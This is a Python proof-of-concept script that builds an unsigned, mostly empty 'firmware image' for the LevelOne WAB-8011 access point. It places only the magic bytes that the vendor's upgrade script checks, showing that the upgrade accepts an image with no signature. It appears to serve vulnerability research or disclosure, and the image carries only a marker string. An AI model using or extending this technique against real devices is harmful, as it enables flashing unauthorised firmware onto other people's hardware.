#!/usr/bin/env python3
"""Build an unsigned "firmware image" for LevelOne WAB-8011 (B13-19) that passes the vendor's only gate.

usage: make_poc_image.py <out.bin> [marker-text] [uImage-offset-hex]

The image contains nothing but the values scanned by lib/upgrade/ap135.sh:37-70 (platform_get_offset):
  offset 0x000000 : "hsqs"  (68737173, SquashFS magic)        -> "rootfs" found at block 0
  offset 0xC60000 : de ad c0 de (JFFS2 end marker)            -> "rootfs-data"
  offset <uImage> : 27 05 19 56 (U-Boot uImage magic)         -> "uImage"
All other bytes are zero (plus a marker string), i.e. there is no file system, no kernel and no
vendor signature / header of any kind.
"""
import hashlib
import sys

out = sys.argv[1]
marker = sys.argv[2] if len(sys.argv) > 2 else "UNSIGNED-POC-B B13-19 (no vendor signature) kernel@0xE30000"
uimage_off = int(sys.argv[3], 16) if len(sys.argv) > 3 else 0xE30000  # same offset as the vendor image

b = bytearray(uimage_off + 0x10000)
b[0:4] = b"hsqs"
b[16:16 + len(marker)] = marker.encode()
b[0xC60000:0xC60004] = bytes.fromhex("deadc0de")
b[uimage_off:uimage_off + 4] = bytes.fromhex("27051956")
b[uimage_off + 64:uimage_off + 64 + len(marker)] = marker.encode()
open(out, "wb").write(b)
print("%s: %d bytes md5=%s sha256=%s" % (out, len(b), hashlib.md5(b).hexdigest(), hashlib.sha256(b).hexdigest()))
